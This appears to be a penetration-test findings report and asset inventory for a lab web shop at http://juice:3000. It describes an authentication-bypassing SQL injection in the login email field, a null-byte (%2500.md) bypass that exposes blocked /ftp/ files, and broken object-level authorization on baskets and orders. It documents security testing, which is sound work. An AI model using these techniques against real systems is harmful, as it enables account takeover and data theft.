- **#160** (observed) Confirmed unauthenticated sensitive-file exposure on http://juice:3000 via the /ftp/ directory listing and a double-encoded null-byte extension-filter bypass (%2500.md), retrieving blocked files such as package.json.bak, encrypt.pyc, coupons_2013.md.bak, package-lock.json.bak, suspicious_errors.yml and eastere.gg; the unauthenticated /file-upload endpoint accepts arbitrary uploads (204) but the feature is deprecated/non-persisting so no upload impact was confirmed.
- **#156** (observed) SQL injection in the email field of POST http://juice:3000/rest/user/login allows authentication bypass and arbitrary account takeover, including issuance of a full admin JWT (id=1, role=admin) with no password, which was used to read the 27-user admin directory (/rest/user/authentication-details) and the admin basket (/rest/basket/1).
- **#149** (observed) Broken object-level authorization confirmed on http://juice:3000: a self-registered customer (id 25, basket 6) read and modified admin's basket/items, read baskets of 5 different users, anonymously retrieved admin orders via /rest/track-order, and accessed the admin-only user directory endpoints.

## Assets

### subdomain (1)
- `juice`

### service (4)
- `http://juice:3000|` · parent: juice
- `http://juice:3000/socket.io/?eio=4&transport=polling|` · parent: juice
- `|`
- `http://juice:3000/ftp/|` · parent: juice

### endpoint (20)
- `http://juice:3000/rest/products/:id/reviews|put` · parent: http://juice:3000|
- `http://juice:3000/api/products/:id|put` · parent: http://juice:3000|
- `http://juice:3000/api/securityanswers|post` · parent: http://juice:3000|
- `http://juice:3000/rest/memories|get` · parent: http://juice:3000|
- `http://juice:3000/rest/track-order/|get` · parent: http://juice:3000|
- `http://juice:3000/rest/products/1/reviews|put/get/patch` · parent: http://juice:3000|
- `http://juice:3000/#/search?q=|get` · parent: http://juice:3000|
- `http://juice:3000/encryptionkeys/jwt.pub|get` · parent: http://juice:3000|
- `http://juice:3000/file-upload|post` · parent: http://juice:3000|
- `|get` · parent: |
- `http://juice:3000/metrics|get` · parent: http://juice:3000|
- `http://juice:3000/rest/user/change-password?current=&new=&repeat=|get` · parent: http://juice:3000|
- `http://juice:3000/rest/user/security-question?email=<email>|get` · parent: http://juice:3000|
- `http://juice:3000/encryptionkeys/premium.key|get` · parent: http://juice:3000|
- `http://juice:3000/rest/user/authentication-details|get` · parent: http://juice:3000|
- `http://juice:3000/profile/image/url|post` · parent: http://juice:3000|
- `http://juice:3000/ftp/|get` · parent: http://juice:3000|
- `http://juice:3000/rest/products/{id}/reviews|` · parent: http://juice:3000|
- `http://juice:3000/#/track-result?id=<orderid>|` · parent: http://juice:3000|
- `http://juice:3000/b2b/v2|` · parent: http://juice:3000|

